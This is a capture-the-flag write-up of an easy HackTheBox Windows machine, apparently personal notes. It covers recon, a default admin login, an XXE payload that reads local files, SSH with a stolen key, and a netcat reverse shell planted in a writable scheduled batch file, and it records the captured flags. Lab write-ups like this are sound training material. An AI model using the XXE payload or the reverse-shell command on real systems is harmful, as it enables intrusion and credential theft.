---
tags: [ctf, htb, web, xxe]
date: 2026-04-12
type: lab
platform: HTB
difficulty: easy
---

IP Address: 10.129.25.82

# Recon
NMAP
``` shell
└──╼ [★]$ nmap -sC -sV -vv -p- -T4 -max-rate 5000 -oN initial_recon.txt 10.129.25.82
...
 PORT    STATE SERVICE  REASON          VERSION
22/tcp  open  ssh      syn-ack ttl 127 OpenSSH for_Windows_8.1 (protocol 2.0)
...

80/tcp  open  http     syn-ack ttl 127 Apache httpd 2.4.41 ((Win64) OpenSSL/1.1.1c PHP/7.2.28)
|_http-server-header: Apache/2.4.41 (Win64) OpenSSL/1.1.1c PHP/7.2.28
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
|_http-title: MegaShopping
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS

443/tcp open  ssl/http syn-ack ttl 127 Apache httpd 2.4.41 ((Win64) OpenSSL/1.1.1c PHP/7.2.28)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
| tls-alpn: 
|_  http/1.1
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
|_http-server-header: Apache/2.4.41 (Win64) OpenSSL/1.1.1c PHP/7.2.28
|_http-title: MegaShopping
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=localhost
| Issuer: commonName=localhost
...
```

1. What version of Apache is running on the target's port 80? Ans: 2.4.41

Checking on http at port 80:

Accidentally accessed the login using `admin:password` credentials

2. What username:password combination logs in successfully? Ans: admin:password

Checking through links, stumbled upon Order that may be susceptible to sql injection:

3. What is the word at the top of the page that accepts user input? Ans: Order

Checking network tab in inspect for request parameters:

4. What XML version is used on the target? Ans: 1.0
5. What does the XXE / XEE attack acronym stand for? Ans: XML External Entity

Upon [searching](https://hackviser.com/tactics/pentesting/web/xxe#php-wrappers-exploitation), and peeking with the official writeup, XEE can be used with the following:
``` html
<?xml version = "1.0"?>
<!DOCTYPE foo [
<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
]>
<order><quantity>1</quantity><item>
&xxe;
</item><address>1</address></order>
```

It now shows:

# Foothold
Also, checking on html showed `Daniel`, which is a probable admin

6. What username can we find on the webpage's HTML code? Ans: Daniel

Maybe check for the user Daniel using XXE:

Saving `id_rsa` and `ssh daniel@{IP Address}`:

Getting user.txt from `\Desktop`:
``` powershell
daniel@MARKUP C:\Users\daniel\Desktop>dir 
 Volume in drive C has no label. 
 Volume Serial Number is BA76-B4E3

 Directory of C:\Users\daniel\Desktop

03/05/2020  07:18 AM    <DIR>          .
03/05/2020  07:18 AM    <DIR>          ..
03/05/2020  07:18 AM                35 user.txt
               1 File(s)             35 bytes
               2 Dir(s)   7,374,237,696 bytes free

daniel@MARKUP C:\Users\daniel\Desktop>

PS C:\Users\daniel\Desktop> cat user.txt
032d2fc8952a8c24e39c8f0ee9918ef7 
```

# Priv Esc
Checking `C:\`

Check privileges of `job.bat`:
``` powershell
PS C:\Log-Management> icacls job.bat
job.bat BUILTIN\Users:(F)
        NT AUTHORITY\SYSTEM:(I)(F)
        BUILTIN\Administrators:(I)(F)
        BUILTIN\Users:(I)(RX)

Successfully processed 1 files; Failed processing 0 files
```

The `BUILTIN\Users:(F)` means that `job.bat` has full privilege, hence will be run by Admin level.

Checking inside `job.bat`:
``` powershell
@echo off 
FOR /F "tokens=1,2*" %%V IN ('bcdedit') DO SET adminTest=%%V
IF (%adminTest%)==(Access) goto noAdmin
for /F "tokens=*" %%G in ('wevtutil.exe el') DO (call :do_clear "%%G")
echo.
echo Event Logs have been cleared!
goto theEnd
:do_clear
wevtutil.exe cl %1
goto :eof
:noAdmin
echo You must run this script as an Administrator!
:theEnd
exit
```

8. What executable is mentioned in the file mentioned before? Ans: wevtutil.exe

Download [netcat](https://github.com/rahuldottech/netcat-for-windows/releases/download/1.12/nc64.exe) and `wget` to the machine. Then run the following
``` shell
daniel@MARKUP C:\Log-Management>echo C:\Log-Management\nc64.exe -e cmd.exe 10.10.14.134 4444 > job.bat 
```

Wait for the scheduler, and the reverse shell works:
``` shell
└──╼ [★]$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.14.134] from (UNKNOWN) [10.129.25.110] 49677
```

```powershell
Microsoft Windows [Version 10.0.17763.107]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
whoami
markup\administrator
```

Now, `cd` to `C:\Users\Administrator\Desktop` and obtain `root.txt`:
``` shell
C:\Users\Administrator\Desktop>dir
...
03/05/2020  07:33 AM    <DIR>          .
03/05/2020  07:33 AM    <DIR>          ..
03/05/2020  07:33 AM                70 root.txt
               1 File(s)             70 bytes
               2 Dir(s)   7,418,167,296 bytes free

C:\Users\Administrator\Desktop>powershell

Windows PowerShell 
Copyright (C) Microsoft Corporation. All rights reserved.

PS C:\Users\Administrator\Desktop> cat root.txt
cat root.txt
f574a3e7650cebd8c39784299cb570f8
```

